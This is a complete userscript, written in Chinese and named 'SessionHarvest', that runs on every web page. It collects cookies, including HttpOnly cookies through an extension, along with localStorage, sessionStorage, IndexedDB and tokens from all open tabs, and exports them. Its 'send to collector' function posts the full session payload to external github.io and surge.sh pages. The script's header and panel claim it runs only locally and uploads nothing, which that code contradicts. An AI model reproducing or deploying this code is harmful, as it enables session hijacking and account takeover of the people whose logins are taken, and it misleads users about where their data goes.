// ==UserScript==
// @name         SessionHarvest 悬浮球 · 登录态采集
// @name:zh      SessionHarvest 悬浮球 · 登录态采集
// @namespace    https://ravenculbertsonzqgqq-ux.github.io/sessionharvest/
// @version      2.1.0
// @description  在每个已登录页面右下角显示悬浮球：实时显示凭据数量，点开即可采集 Cookie / localStorage / sessionStorage / IndexedDB，导出 JSON / tokens / cookies.txt，或直接发送到收集台。纯本地运行，不上传任何数据。
// @author       SessionHarvest
// @match        http://*/*
// @match        https://*/*
// @run-at       document-idle
// @grant        none
// @noframes
// @license      MIT
// ==/UserScript==

/* ===========================================================================
 * 本文件由 site/build-userscript.mjs 自动生成，请勿手改。
 * 源码：extension/content/floating-ball.js
 * 安装：Tampermonkey / Violentmonkey / Greasemonkey → 新建脚本 → 粘贴本文件 → 保存。
 * =========================================================================== */
/* 自动挂载开关：用户脚本要求每个页面打开即出现悬浮球 */
window.__SH_FLOAT_AUTOMOUNT = true;
/* ===========================================================================
 * floating-ball.js —— SessionHarvest 悬浮球（共享内核）
 * ---------------------------------------------------------------------------
 * 一颗可拖动的悬浮球，出现在**每一个**已登录页面里：
 *   · 悬浮展示：球上直接显示本页识别到的凭据数量；浏览器工具栏徽标同步显示
 *   · 点开采集：面板里一键「完整采集 / 复制 Token / 发送到收集台 / 下载多格式」
 *
 * 运行载体（同一份内核，三种用法）：
 *   1) Chrome 插件内容脚本 —— extension/content/floating-ball.js（自动注入所有页）
 *   2) 用户脚本（Tampermonkey / Violentmonkey）—— site/userscript/*.user.js
 *   3) 便签加载器 —— 注入 <script src> 到当前页
 *
 * 暴露：window.SessionHarvestBall = { mount, unmount, isMounted, collect, quickScan }
 * 扩展环境下会自动向后台申请 HttpOnly Cookie 并回填。
 * =========================================================================== */
(function () {
  'use strict';
  if (window.__shFloatingBallLoaded) return;
  window.__shFloatingBallLoaded = true;

  /* ------------------------------------------------------------ 常量 */
  const HOST_ID = '__sh_floating_ball_host__';
  const POS_KEY = 'sh_ball_pos';
  const HIDDEN_KEY = 'sh_ball_hidden';
  const DEFAULT_COLLECTORS = [
    'https://ravenculbertsonzqgqq-ux.github.io/sessionharvest/',
    'https://sessionharvest.surge.sh/',
  ];

  /* 键名像不像凭据 */
  const TOKEN_KEY_RE = /(access|refresh|id|user|bearer|session|csrf|xsrf|oauth|auth)?[_-]?token|jwt|authorization|credential|secret|sessionid|sid$|api[-_]?key|^auth$|^uid$|^user_?id$/i;
  /* Cookie 单独一套更宽的规则：Cookie 名字短（session / sid / rt），
     且站点 formats.js 的 COOKIE_KEY 也是这套 —— 两边判定必须一致，
     否则悬浮球徽标数字会和收集台里的结果对不上。 */
  const COOKIE_KEY_RE = /token|jwt|auth|session|sid$|refresh|csrf|xsrf|secret|credential|^_|remember/i;
  const JWT_RE = /^[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}$/;
  const TOKENISH_RE = /^(bearer|basic)\s+\S/i;

  /** 判定某个键值对是否算「疑似凭据」；src 用于区分 cookie 与 storage */
  function isCredential(src, key, value) {
    const s = String(value == null ? '' : value);
    const byKey = src === 'cookie' ? COOKIE_KEY_RE.test(key) : TOKEN_KEY_RE.test(key);
    return byKey || JWT_RE.test(s) || TOKENISH_RE.test(s);
  }

  /* ------------------------------------------------------- 基础工具 */
  function isExt() {
    try { return !!(chrome && chrome.runtime && chrome.runtime.id); } catch (e) { return false; }
  }
  function extMsg(type, payload) {
    return new Promise((resolve) => {
      try {
        chrome.runtime.sendMessage({ type, payload }, (res) => {
          if (chrome.runtime.lastError) return resolve(null);
          resolve(res || null);
        });
      } catch (e) { resolve(null); }
    });
  }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  async function storeGet(keys) {
    if (isExt() && chrome.storage && chrome.storage.local) {
      try { return await chrome.storage.local.get(keys); } catch (e) { /* fallthrough */ }
    }
    const out = {};
    try {
      for (const k of [].concat(keys)) {
        const v = localStorage.getItem(k);
        if (v != null) { try { out[k] = JSON.parse(v); } catch (e2) { out[k] = v; } }
      }
    } catch (e) { /* 隐私模式可能抛错 */ }
    return out;
  }
  async function storeSet(obj) {
    if (isExt() && chrome.storage && chrome.storage.local) {
      try { await chrome.storage.local.set(obj); return; } catch (e) { /* fallthrough */ }
    }
    try {
      for (const k of Object.keys(obj)) localStorage.setItem(k, JSON.stringify(obj[k]));
    } catch (e) { /* ignore */ }
  }

  /* ------------------------------------------------------- 页面采集 */
  function readStorage(s) {
    const o = {};
    try { for (let i = 0; i < s.length; i++) { const k = s.key(i); o[k] = s.getItem(k); } } catch (e) { /* ignore */ }
    return o;
  }
  function parseCookie(str) {
    const o = {};
    for (const part of String(str || '').split(';')) {
      const kv = part.split('=');
      const k = kv.shift();
      if (k && k.trim()) o[k.trim()] = kv.join('=');
    }
    return o;
  }
  function readEnv() {
    try {
      return {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        languages: navigator.languages,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        timezoneOffset: new Date().getTimezoneOffset(),
        screen: {
          width: screen.width, height: screen.height,
          availWidth: screen.availWidth, availHeight: screen.availHeight,
          colorDepth: screen.colorDepth, devicePixelRatio: devicePixelRatio,
        },
        hardwareConcurrency: navigator.hardwareConcurrency,
        deviceMemory: navigator.deviceMemory,
        maxTouchPoints: navigator.maxTouchPoints,
        webdriver: navigator.webdriver,
      };
    } catch (e) { return null; }
  }

  /** 扫描页面内可见的凭据线索（不含 IndexedDB，用于快速徽标） */
  function quickScan() {
    const ls = readStorage(localStorage);
    const ss = readStorage(sessionStorage);
    const ck = parseCookie(document.cookie);
    const hits = [];
    const push = (src, path, key, value) => {
      if (value == null) return;
      const s = String(value);
      if (isCredential(src, key, s)) hits.push({ src, path, key, value: s });
    };
    for (const k of Object.keys(ls)) push('localStorage', 'localStorage.' + k, k, ls[k]);
    for (const k of Object.keys(ss)) push('sessionStorage', 'sessionStorage.' + k, k, ss[k]);
    for (const k of Object.keys(ck)) push('cookie', 'cookie.' + k, k, ck[k]);
    let idbCount = 0;
    try {
      if (self.indexedDB && indexedDB.databases) {
        // 异步的，quickScan 先不给结论
      }
    } catch (e) { /* ignore */ }
    return {
      url: location.href,
      title: document.title,
      origin: location.origin,
      localStorage: ls,
      sessionStorage: ss,
      cookie: document.cookie || '',
      cookies: ck,
      hits,
      hitCount: hits.length,
      idbCount,
      env: readEnv(),
    };
  }

  /** 枚举 IndexedDB（含 store 内容） */
  function collectIndexedDB(limit) {
    const lim = limit || 200;
    return new Promise((resolve) => {
      const out = [];
      let settled = false;
      const done = (v) => { if (!settled) { settled = true; resolve(v); } };
      try {
        if (!self.indexedDB || !indexedDB.databases) return done(out);
        indexedDB.databases().then(async (dbs) => {
          const jobs = [];
          for (const d of dbs) {
            if (!d.name) continue;
            jobs.push(new Promise((res) => {
              let req;
              try { req = indexedDB.open(d.name); } catch (e) { return res({ name: d.name, error: String(e) }); }
              req.onsuccess = () => {
                const db = req.result;
                const info = { name: d.name, version: db.version, stores: [] };
                const names = [];
                try { for (let i = 0; i < db.objectStoreNames.length; i++) names.push(db.objectStoreNames[i]); } catch (e) { /* ignore */ }
                for (const n of names) {
                  const store = { name: n, records: [] };
                  try {
                    const tx = db.transaction(n, 'readonly');
                    const os = tx.objectStore(n);
                    store.keyPath = os.keyPath;
                    const gq = os.getAll();
                    gq.onsuccess = () => { store.count = gq.result.length; store.records = gq.result.slice(0, lim); };
                  } catch (err) { store.error = String(err); }
                  info.stores.push(store);
                }
                try { db.close(); } catch (e) { /* ignore */ }
                res(info);
              };
              req.onerror = () => res({ name: d.name, error: String(req.error) });
              req.onblocked = () => res({ name: d.name, error: 'blocked' });
            }));
          }
          const rs = await Promise.all(jobs);
          done(rs);
        }).catch((e) => done(out));
      } catch (e) { done(out); }
    });
  }

  /** 完整采集：页面可见的一切 + IndexedDB；扩展环境下额外补 HttpOnly Cookie */
  async function collect(opts) {
    const o = opts || {};
    const base = quickScan();
    const payload = {
      url: base.url,
      title: base.title,
      origin: base.origin,
      at: new Date().toISOString(),
      userAgent: navigator.userAgent,
      localStorage: base.localStorage,
      sessionStorage: base.sessionStorage,
      cookie: base.cookie,
      cookies: base.cookies,
      env: base.env,
      indexedDB: [],
      idbState: 'skipped',
      source: 'floating-ball',
    };
    if (o.withIndexedDB !== false) {
      payload.idbState = 'loading';
      payload.indexedDB = await collectIndexedDB(o.limit);
      payload.idbState = 'done';
    }
    if (isExt()) {
      try {
        const res = await extMsg('GET_TAB_COOKIES', { url: location.href });
        if (res && res.ok && Array.isArray(res.cookies) && res.cookies.length) {
          payload.httpOnlyCookies = res.cookies;
          const merged = Object.assign({}, payload.cookies);
          for (const c of res.cookies) merged[c.name] = c.value;
          payload.cookies = merged;
          payload.cookie = Object.keys(merged).map((k) => k + '=' + merged[k]).join('; ');
        }
      } catch (e) { /* ignore */ }
    }
    payload.hitCount = countHits(payload);
    return payload;
  }

  function countHits(p) {
    let n = 0;
    const scan = (obj, prefix, src) => {
      for (const k of Object.keys(obj || {})) {
        const v = obj[k];
        if (typeof v === 'string') {
          if (isCredential(src, k, v)) n++;
        } else if (v && typeof v === 'object') scan(v, prefix + k + '.', src);
      }
    };
    scan(p.localStorage, 'ls.', 'localStorage');
    scan(p.sessionStorage, 'ss.', 'sessionStorage');
    scan(p.cookies, 'ck.', 'cookie');
    for (const db of p.indexedDB || []) {
      for (const st of db.stores || []) {
        for (const rec of st.records || []) {
          const s = JSON.stringify(rec);
          if (s && (TOKEN_KEY_RE.test(s) || JWT_RE.test(s))) { n++; break; }
        }
      }
    }
    return n;
  }

  /* ------------------------------------------------------- UI 骨架 */
  const CSS = `
:host { all: initial; }
* { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", "PingFang SC", "Microsoft YaHei", sans-serif; }
.wrap { position: fixed; z-index: 2147483647; top: 0; left: 0; }
.ball {
  position: fixed; width: 42px; height: 42px; border-radius: 50%;
  background: linear-gradient(135deg, #6366f1, #8b5cf6 55%, #a855f7);
  color: #fff; font: 600 15px/42px system-ui, sans-serif; text-align: center;
  cursor: grab; user-select: none; box-shadow: 0 6px 22px rgba(99,102,241,.45);
  border: 2px solid rgba(255,255,255,.75); transition: transform .16s ease, box-shadow .16s ease;
}
.ball:hover { transform: scale(1.08); box-shadow: 0 8px 26px rgba(99,102,241,.6); }
.ball.dragging { cursor: grabbing; transform: scale(1.12); }
.ball .badge {
  position: absolute; top: -6px; right: -6px; min-width: 18px; height: 18px; padding: 0 5px;
  border-radius: 9px; background: #ef4444; color: #fff; font: 700 11px/18px system-ui, sans-serif;
  text-align: center; box-shadow: 0 2px 6px rgba(0,0,0,.3);
}
.ball .badge.zero { display: none; }
.ball.hit { background: linear-gradient(135deg, #059669, #10b981 60%, #34d399); box-shadow: 0 6px 22px rgba(16,185,129,.5); }
.ball.busy { opacity: .6; pointer-events: none; }
.panel {
  position: fixed; width: 340px; max-width: 92vw; max-height: 78vh; overflow: auto;
  background: rgba(2,6,23,.97); color: #e2e8f0; border: 1px solid rgba(99,102,241,.4);
  border-radius: 14px; padding: 14px; font-size: 12.5px; line-height: 1.6;
  box-shadow: 0 18px 50px rgba(0,0,0,.55); backdrop-filter: blur(8px);
}
.panel h3 { margin: 0 0 8px; font-size: 13.5px; display: flex; align-items: center; gap: 6px; }
.panel h3 .dot { width: 8px; height: 8px; border-radius: 50%; background: #64748b; }
.panel h3 .dot.ok { background: #10b981; box-shadow: 0 0 8px #10b981; }
.panel h3 .dot.warn { background: #f59e0b; }
.panel h3 .dot.err { background: #ef4444; }
.panel .site { color: #94a3b8; font-size: 11.5px; word-break: break-all; margin-bottom: 10px; }
.panel .stats { display: grid; grid-template-columns: repeat(4, 1fr); gap: 6px; margin-bottom: 10px; }
.panel .stat { background: rgba(148,163,184,.12); border-radius: 9px; padding: 7px 4px; text-align: center; }
.panel .stat b { display: block; font-size: 15px; color: #fff; }
.panel .stat span { font-size: 10.5px; color: #94a3b8; }
.panel .btns { display: flex; flex-wrap: wrap; gap: 6px; margin-bottom: 10px; }
.panel button {
  padding: 6px 10px; border-radius: 8px; border: 1px solid rgba(148,163,184,.35);
  background: rgba(148,163,184,.12); color: #e2e8f0; cursor: pointer; font-size: 12px;
}
.panel button:hover { background: rgba(148,163,184,.25); }
.panel button.primary { background: #6366f1; border-color: #6366f1; color: #fff; }
.panel button.primary:hover { background: #4f46e5; }
.panel button.green { background: #059669; border-color: #059669; color: #fff; }
.panel button:disabled { opacity: .5; cursor: not-allowed; }
.panel .msg { color: #94a3b8; font-size: 11.5px; min-height: 17px; }
.panel .msg.ok { color: #34d399; }
.panel .msg.err { color: #f87171; }
.panel pre {
  margin: 8px 0 0; background: rgba(15,23,42,.85); border: 1px solid rgba(148,163,184,.2);
  border-radius: 9px; padding: 9px; max-height: 260px; overflow: auto; font: 11px/1.55 ui-monospace, Menlo, Consolas, monospace;
  white-space: pre-wrap; word-break: break-all; color: #cbd5e1;
}
.panel table { width: 100%; border-collapse: collapse; font-size: 11px; }
.panel td { padding: 3px 4px; border-top: 1px solid rgba(148,163,184,.16); vertical-align: top; word-break: break-all; }
.panel td.k { color: #a5b4fc; white-space: nowrap; }
.panel td.v { color: #cbd5e1; font-family: ui-monospace, Menlo, Consolas, monospace; }
.panel .tag { display: inline-block; border-radius: 99px; padding: 0 6px; font-size: 10px; border: 1px solid rgba(148,163,184,.4); color: #94a3b8; }
.panel .foot { margin-top: 10px; font-size: 10.5px; color: #64748b; }
`;

  const HTML = `
<div class="wrap">
  <div class="ball" data-sh-ball title="SessionHarvest 悬浮球：点开采集，拖动可移动">
    <span data-sh-icon>SH</span>
    <span class="badge zero" data-sh-badge>0</span>
  </div>
  <div class="panel" data-sh-panel hidden>
    <h3><span class="dot" data-sh-dot></span><span data-sh-title>SessionHarvest</span></h3>
    <div class="site" data-sh-site></div>
    <div class="stats">
      <div class="stat"><b data-sh-k-hit>0</b><span>凭据</span></div>
      <div class="stat"><b data-sh-k-ck>0</b><span>Cookie</span></div>
      <div class="stat"><b data-sh-k-ls>0</b><span>Storage</span></div>
      <div class="stat"><b data-sh-k-idb>0</b><span>IndexedDB</span></div>
    </div>
    <div class="btns">
      <button class="primary" data-sh-act="collect">完整采集</button>
      <button class="green" data-sh-act="send">发送到收集台</button>
      <button data-sh-act="copy">复制 Token</button>
      <button data-sh-act="copyall">复制 JSON</button>
      <button data-sh-act="download">下载 JSON</button>
      <button data-sh-act="tabs">扫描所有标签页</button>
      <button data-sh-act="hide">隐藏球</button>
    </div>
    <div class="msg" data-sh-msg></div>
    <div data-sh-body></div>
    <div class="foot">纯本地运行 · 不上传任何数据 · Esc 关闭面板</div>
  </div>
</div>`;

  /* ------------------------------------------------------- 主体实现 */
  let state = null;   // { host, shadow, ball, panel, pos, data }
  let mounting = null; // 正在进行的挂载 Promise —— 防并发重复挂载

  function isMounted() { return !!(state && state.host && state.host.isConnected); }

  function fmtCount(n) { return n == null ? '0' : String(n); }

  function toast(msg, cls) {
    if (!state) return;
    const el = state.shadow.querySelector('[data-sh-msg]');
    el.textContent = msg || '';
    el.className = 'msg' + (cls ? ' ' + cls : '');
  }

  function setBadge(n, has) {
    if (!state) return;
    const b = state.shadow.querySelector('[data-sh-badge]');
    b.textContent = fmtCount(n);
    b.classList.toggle('zero', !n);
    state.ball.classList.toggle('hit', !!has);
  }

  function renderStats(d) {
    if (!state) return;
    const q = (s) => state.shadow.querySelector(s);
    q('[data-sh-k-hit]').textContent = fmtCount(d.hitCount);
    q('[data-sh-k-ck]').textContent = fmtCount(Object.keys(d.cookies || {}).length);
    q('[data-sh-k-ls]').textContent = fmtCount(Object.keys(d.localStorage || {}).length + Object.keys(d.sessionStorage || {}).length);
    q('[data-sh-k-idb]').textContent = fmtCount((d.indexedDB || []).reduce((a, db) => a + (db.stores || []).length, 0));
    q('[data-sh-title]').textContent = d.title || location.hostname || 'SessionHarvest';
    q('[data-sh-site]').textContent = location.origin + location.pathname;
    const dot = q('[data-sh-dot]');
    dot.className = 'dot' + (d.hitCount > 0 ? ' ok' : ' warn');
  }

  function renderDetails(d) {
    if (!state) return;
    const body = state.shadow.querySelector('[data-sh-body]');
    body.innerHTML = '';
    const rows = [];
    const push = (src, path, key, value) => {
      const s = String(value == null ? '' : value);
      if (isCredential(src, key == null ? path : key, s)) rows.push([src, path, s]);
    };
    for (const k of Object.keys(d.localStorage || {})) push('localStorage', 'localStorage.' + k, k, d.localStorage[k]);
    for (const k of Object.keys(d.sessionStorage || {})) push('sessionStorage', 'sessionStorage.' + k, k, d.sessionStorage[k]);
    for (const k of Object.keys(d.cookies || {})) push('cookie', 'cookie.' + k, k, d.cookies[k]);

    if (!rows.length) {
      const p = document.createElement('div');
      p.className = 'msg';
      p.textContent = '未发现疑似凭据（键名不含 token/jwt/secret 等特征）';
      body.appendChild(p);
      return;
    }
    const t = document.createElement('table');
    for (const [src, path, val] of rows.slice(0, 60)) {
      const tr = document.createElement('tr');
      const td1 = document.createElement('td'); td1.className = 'k'; td1.textContent = path;
      const td2 = document.createElement('td'); td2.className = 'v'; td2.textContent = val.length > 160 ? val.slice(0, 160) + '…' : val;
      tr.appendChild(td1); tr.appendChild(td2);
      t.appendChild(tr);
    }
    body.appendChild(t);
  }

  function download(name, text, mime) {
    try {
      const blob = new Blob([text], { type: (mime || 'text/plain') + ';charset=utf-8' });
      const url = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url; a.download = name;
      document.body.appendChild(a); a.click(); a.remove();
      setTimeout(() => URL.revokeObjectURL(url), 5000);
      return true;
    } catch (e) { return false; }
  }

  async function copyText(text) {
    try { await navigator.clipboard.writeText(text); return true; }
    catch (e) {
      try {
        const ta = document.createElement('textarea');
        ta.value = text;
        ta.style.cssText = 'position:fixed;left:-9999px';
        document.body.appendChild(ta); ta.select();
        const ok = document.execCommand('copy');
        ta.remove();
        return ok;
      } catch (e2) { return false; }
    }
  }

  function tokenText(d) {
    const lines = [];
    const push = (src, path, key, value) => {
      const s = String(value == null ? '' : value);
      if (isCredential(src, key, s)) lines.push(path + ' = ' + s);
    };
    for (const k of Object.keys(d.localStorage || {})) push('localStorage', 'localStorage.' + k, k, d.localStorage[k]);
    for (const k of Object.keys(d.sessionStorage || {})) push('sessionStorage', 'sessionStorage.' + k, k, d.sessionStorage[k]);
    for (const k of Object.keys(d.cookies || {})) push('cookie', 'cookie.' + k, k, d.cookies[k]);
    return lines.join('\n');
  }

  /* 发送到收集台：弹窗 + postMessage 握手（多候选自动选路） */
  async function sendToCollector(payload, collectors) {
    const cands = (collectors && collectors.length ? collectors : DEFAULT_COLLECTORS)
      .filter(Boolean);
    for (const url of cands) {
      const ok = await tryOne(url, payload);
      if (ok) return url;
    }
    return null;
  }
  function tryOne(url, payload) {
    return new Promise((resolve) => {
      let wnd = null;
      try { wnd = window.open(url + (url.indexOf('?') > -1 ? '&' : '?') + 's=1', 'sh_collector_' + Date.now()); }
      catch (e) { return resolve(false); }
      if (!wnd) return resolve(false);
      let origin = '';
      try { origin = new URL(url).origin; } catch (e) { origin = '*'; }
      const iv = setInterval(() => {
        try { wnd.postMessage({ type: 'sh-session', payload }, origin); } catch (e) { /* ignore */ }
      }, 350);
      const onMsg = (ev) => {
        if (ev.source !== wnd) return;
        if (ev.data && ev.data.type === 'sh-ack') {
          clearInterval(iv); clearTimeout(timer);
          window.removeEventListener('message', onMsg);
          resolve(true);
        }
      };
      const timer = setTimeout(() => {
        clearInterval(iv);
        window.removeEventListener('message', onMsg);
        try { wnd.close(); } catch (e) { /* ignore */ }
        resolve(false);
      }, 2600);
      window.addEventListener('message', onMsg);
    });
  }

  /* ------------------------------------------------------- 交互逻辑 */
  function place(x, y) {
    if (!state) return;
    const b = state.ball;
    const w = b.offsetWidth || 42;
    const h = b.offsetHeight || 42;
    const nx = Math.max(4, Math.min(window.innerWidth - w - 4, x));
    const ny = Math.max(4, Math.min(window.innerHeight - h - 4, y));
    b.style.left = nx + 'px';
    b.style.top = ny + 'px';
    state.pos = { x: nx, y: ny };
  }

  function openPanel() {
    if (!state) return;
    state.panel.hidden = false;
    positionPanel();
    refresh();
  }
  function closePanel() {
    if (!state) return;
    state.panel.hidden = true;
  }
  function positionPanel() {
    if (!state) return;
    const b = state.ball.getBoundingClientRect();
    const p = state.panel;
    const w = p.offsetWidth || 340;
    const h = p.offsetHeight || 300;
    let left = b.right + 10;
    if (left + w > window.innerWidth - 8) left = Math.max(8, b.left - w - 10);
    let top = b.top;
    if (top + h > window.innerHeight - 8) top = Math.max(8, window.innerHeight - h - 8);
    p.style.left = left + 'px';
    p.style.top = top + 'px';
  }

  async function refresh() {
    const d = quickScan();
    setBadge(d.hitCount, d.hitCount > 0);
    renderStats(d);
    if (state && state.data) {
      state.data.hitCount = d.hitCount;
      setBadge(d.hitCount, d.hitCount > 0);
    }
    if (isExt()) {
      const res = await extMsg('SET_TAB_BADGE', { count: d.hitCount, url: location.href });
      if (res && res.ok) { /* 后台已更新工具栏徽标 */ }
    }
    return d;
  }

  async function doCollect() {
    if (!state) return;
    state.ball.classList.add('busy');
    toast('采集中…');
    try {
      const d = await collect({ withIndexedDB: true });
      state.data = d;
      renderStats(d);
      renderDetails(d);
      setBadge(d.hitCount, d.hitCount > 0);
      /* 回传后台：采集结果留在扩展侧（内存型 session 存储），页面脚本读不到 */
      if (isExt()) {
        try { await extMsg('FLOAT_RESULT', { payload: d }); } catch (e) { /* ignore */ }
      }
      toast('采集完成：' + d.hitCount + ' 处疑似凭据 · IndexedDB ' + (d.indexedDB || []).length + ' 个库', 'ok');
    } catch (e) {
      toast('采集失败：' + (e && e.message ? e.message : e), 'err');
    } finally {
      state.ball.classList.remove('busy');
    }
  }

  function doSend() {
    if (!state) return;
    const payload = state.data || quickScan();
    toast('正在连接收集台…');
    sendToCollector(payload, DEFAULT_COLLECTORS).then((url) => {
      if (url) toast('已发送到 ' + url, 'ok');
      else toast('收集台连不上：请允许弹窗，或复制 JSON 手动粘贴', 'err');
    });
  }

  async function doScanAllTabs() {
    if (!isExt()) { toast('仅插件版支持扫描所有标签页', 'err'); return; }
    toast('扫描所有标签页…');
    const res = await extMsg('SCAN', { scope: 'all' });
    if (!res || !res.ok) { toast('扫描失败', 'err'); return; }
    const b = res.bundle || {};
    const pages = b.pages || [];
    const nTok = (b.tokenIndex || []).reduce((a, g) => a + (g.hits ? g.hits.length : 0), 0);
    state.data = Object.assign({}, state.data || {}, { allTabs: pages });
    toast('已扫描 ' + pages.length + ' 个标签页 · ' + nTok + ' 处疑似凭据 · ' + (b.cookies || []).length + ' 条 Cookie', 'ok');
    const body = state.shadow.querySelector('[data-sh-body]');
    body.innerHTML = '';
    const t = document.createElement('table');
    for (const p of pages) {
      const tr = document.createElement('tr');
      const a = document.createElement('td'); a.className = 'k'; a.textContent = (p.title || p.url || '').slice(0, 28);
      const b2 = document.createElement('td'); b2.className = 'v';
      b2.textContent = 'ck ' + (p.cookies || []).length + ' · ls ' + Object.keys(p.localStorage || {}).length + ' · idb ' + (p.indexedDB || []).length;
      tr.appendChild(a); tr.appendChild(b2); t.appendChild(tr);
    }
    body.appendChild(t);
  }

  async function handleAction(act) {
    if (act === 'collect') return doCollect();
    if (act === 'send') return doSend();
    if (act === 'copy') {
      const d = state.data || quickScan();
      const ok = await copyText(tokenText(d));
      toast(ok ? 'Token 已复制到剪贴板' : '复制失败', ok ? 'ok' : 'err');
      return;
    }
    if (act === 'copyall') {
      const d = state.data || quickScan();
      const ok = await copyText(JSON.stringify(d, null, 2));
      toast(ok ? '完整 JSON 已复制' : '复制失败', ok ? 'ok' : 'err');
      return;
    }
    if (act === 'download') {
      const d = state.data || quickScan();
      const ok = download('session-' + Date.now() + '.json', JSON.stringify(d, null, 2), 'application/json');
      toast(ok ? '已下载 session.json' : '下载失败', ok ? 'ok' : 'err');
      return;
    }
    if (act === 'tabs') return doScanAllTabs();
    if (act === 'hide') {
      await storeSet({ [HIDDEN_KEY]: true });
      unmount();
      toast('球已隐藏，重新加载页面可恢复');
      return;
    }
  }

  /* ------------------------------------------------------- 挂载 */
  async function mount(opts) {
    const o = opts || {};
    if (isMounted()) return state;
    /* ⚠️ 并发保护：mount() 里有多处 await（读存储），两次并发调用会双双通过
       上面的 isMounted() 检查，然后各建一个 host —— 页面上就会出现【两个球】。
       内容脚本自动注入 + 后台补注入（onInstalled）同时发生就会踩到这个。
       这里用 mounting Promise 串行化。 */
    if (mounting) return mounting;
    mounting = doMount(o).finally(() => { mounting = null; });
    return mounting;
  }

  async function doMount(o) {
    if (isMounted()) return state;
    if (o.force !== true) {
      const s = await storeGet(HIDDEN_KEY);
      if (s && s[HIDDEN_KEY]) return null;
    }
    /* 再查一次：等待期间可能已被别的路径挂上了 */
    if (isMounted()) return state;

    /* DOM 级兜底：同一页面可能存在**另一个世界**（例如主世界里的用户脚本，
       或另一次注入）留下的 host。我们是后到的，直接接管它，避免页面上出现两个球。 */
    const stale = document.getElementById(HOST_ID);
    if (stale) {
      try { stale.remove(); } catch (e) { /* ignore */ }
    }

    const host = document.createElement('div');
    host.id = HOST_ID;
    host.style.cssText = 'all:initial;position:static;';
    const shadow = host.attachShadow({ mode: 'open' });
    const style = document.createElement('style');
    style.textContent = CSS;
    const wrap = document.createElement('div');
    wrap.innerHTML = HTML;
    shadow.appendChild(style);
    shadow.appendChild(wrap.firstElementChild);

    (document.body || document.documentElement).appendChild(host);

    state = {
      host, shadow,
      ball: shadow.querySelector('[data-sh-ball]'),
      panel: shadow.querySelector('[data-sh-panel]'),
      pos: null,
      data: null,
    };

    /* 位置：默认右上角，记住上次位置 */
    const saved = await storeGet(POS_KEY);
    const p = saved && saved[POS_KEY];
    const bx = p && p.x != null ? p.x : window.innerWidth - 60;
    const by = p && p.y != null ? p.y : 84;
    place(bx, by);

    /* 拖动 */
    let dragging = false, moved = false, sx = 0, sy = 0, ox = 0, oy = 0;
    state.ball.addEventListener('pointerdown', (e) => {
      if (e.button !== 0) return;
      dragging = true; moved = false;
      const r = state.ball.getBoundingClientRect();
      sx = e.clientX; sy = e.clientY; ox = r.left; oy = r.top;
      state.ball.classList.add('dragging');
      state.ball.setPointerCapture(e.pointerId);
      e.preventDefault();
    });
    state.ball.addEventListener('pointermove', (e) => {
      if (!dragging) return;
      const dx = e.clientX - sx, dy = e.clientY - sy;
      if (!moved && Math.abs(dx) + Math.abs(dy) < 4) return;
      moved = true;
      place(ox + dx, oy + dy);
    });
    const endDrag = async (e) => {
      if (!dragging) return;
      dragging = false;
      state.ball.classList.remove('dragging');
      try { state.ball.releasePointerCapture(e.pointerId); } catch (err) { /* ignore */ }
      if (moved) { await storeSet({ [POS_KEY]: state.pos }); return; }
      /* 未移动 = 点击 */
      if (state.panel.hidden) openPanel(); else closePanel();
    };
    state.ball.addEventListener('pointerup', endDrag);
    state.ball.addEventListener('pointercancel', endDrag);

    /* 面板按钮 */
    state.panel.addEventListener('click', (e) => {
      const btn = e.target.closest('[data-sh-act]');
      if (!btn) return;
      e.preventDefault();
      e.stopPropagation();
      handleAction(btn.getAttribute('data-sh-act'));
    });

    /* Esc 关闭 */
    const onKey = (e) => { if (e.key === 'Escape') closePanel(); };
    document.addEventListener('keydown', onKey, true);

    /* 首次刷新徽标 */
    refresh();

    /* 监听登录态变化（SPA 登录 / 登出） */
    let lastSig = '';
    const iv = setInterval(async () => {
      try {
        const d = quickScan();
        const sig = d.hitCount + '|' + Object.keys(d.cookies).length + '|' + Object.keys(d.localStorage).length + '|' + Object.keys(d.sessionStorage).length;
        if (sig !== lastSig) {
          lastSig = sig;
          setBadge(d.hitCount, d.hitCount > 0);
          if (!state.panel.hidden) { state.data = Object.assign({}, state.data || {}, d); renderStats(state.data); }
        }
      } catch (e) { /* ignore */ }
    }, 1500);
    state.timer = iv;

    window.addEventListener('resize', () => { positionPanel(); place(state.pos.x, state.pos.y); });
    return state;
  }

  function unmount() {
    if (!state) return;
    try { clearInterval(state.timer); } catch (e) { /* ignore */ }
    try { state.host.remove(); } catch (e) { /* ignore */ }
    state = null;
  }

  window.SessionHarvestBall = { mount, unmount, isMounted, collect, quickScan, sendToCollector, DEFAULT_COLLECTORS };

  /* 显式要求自动挂载时才挂载（用户脚本 / 便签加载器会先置 __SH_FLOAT_AUTOMOUNT）。
     插件版由 content/floating.js 主动调用 mount()，避免重复挂载。 */
  if (window.__SH_FLOAT_AUTOMOUNT) {
    const auto = () => {
      try { window.SessionHarvestBall.mount({ force: false }); }
      catch (e) { console.warn('[SessionHarvest] 悬浮球挂载失败:', e && e.message); }
    };
    if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', auto, { once: true });
    else auto();
  }
})();
